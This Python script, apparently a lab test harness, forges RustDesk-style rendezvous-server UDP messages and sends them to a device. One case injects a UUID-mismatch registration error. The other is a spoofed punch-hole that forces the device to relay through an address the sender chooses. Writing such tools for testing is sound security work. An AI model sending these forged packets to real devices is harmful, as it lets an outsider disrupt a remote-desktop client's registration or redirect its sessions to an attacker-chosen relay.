#!/usr/bin/env python3
"""Usage: python3 -I fake-hbbs.py spoof <device-ip> <device-port> <uuid-mismatch|punch-hole> [<viewer-ip>]

Sends ONE crafted RendezvousMessage datagram from this host (the viewer VM, never hbbs) to the device's registration socket. The field numbers come
from rendezvous.proto of the hbb_common gitlink: RendezvousMessage register_pk_response = 16 (result = 1, UUID_MISMATCH = 2), punch_hole = 9
(socket_addr = 1, relay_server = 2, nat_type = 3, force_relay = 5). Prints the case, the length sent and the field numbers, never a value."""
import socket
import sys

UUID_MISMATCH = 2
ASYMMETRIC = 2
RELAY_PORT = 21117
PEER_PORT = 21118
MAX_PORT = 65535
USAGE = __doc__


def varint(value):
    out = bytearray()
    while value > 0x7F:
        out.append((value & 0x7F) | 0x80)
        value >>= 7
    out.append(value)
    return bytes(out)


def field_varint(number, value):
    return varint(number << 3) + varint(value)


def field_bytes(number, payload):
    return varint((number << 3) | 2) + varint(len(payload)) + payload


def mangle_v4(address, port):
    octets = bytes(int(part) for part in address.split("."))
    packed = (int.from_bytes(octets, "little") << 49) | port
    raw = packed.to_bytes(16, "little")
    return raw.rstrip(b"\x00")


def uuid_mismatch():
    return field_bytes(16, field_varint(1, UUID_MISMATCH)), [16]


def punch_hole(viewer):
    body = field_bytes(1, mangle_v4(viewer, PEER_PORT)) + field_bytes(2, f"{viewer}:{RELAY_PORT}".encode())
    body += field_varint(3, ASYMMETRIC) + field_varint(5, 1)
    return field_bytes(9, body), [9, 1, 2, 3, 5]


def main(argv):
    if len(argv) < 5 or argv[1] != "spoof" or argv[4] not in ("uuid-mismatch", "punch-hole"):
        sys.stderr.write(USAGE + "\n")
        return 2
    device, port, case = argv[2], int(argv[3]), argv[4]
    if not 0 < port <= MAX_PORT:
        sys.stderr.write("port out of range\n")
        return 2
    viewer = argv[5] if len(argv) > 5 else "0.0.0.0"
    payload, fields = uuid_mismatch() if case == "uuid-mismatch" else punch_hole(viewer)
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        sock.sendto(payload, (device, port))
    sys.stdout.write(f"sent {case}: {len(payload)} bytes, fields {fields}\n")
    return 0


sys.exit(main(sys.argv))
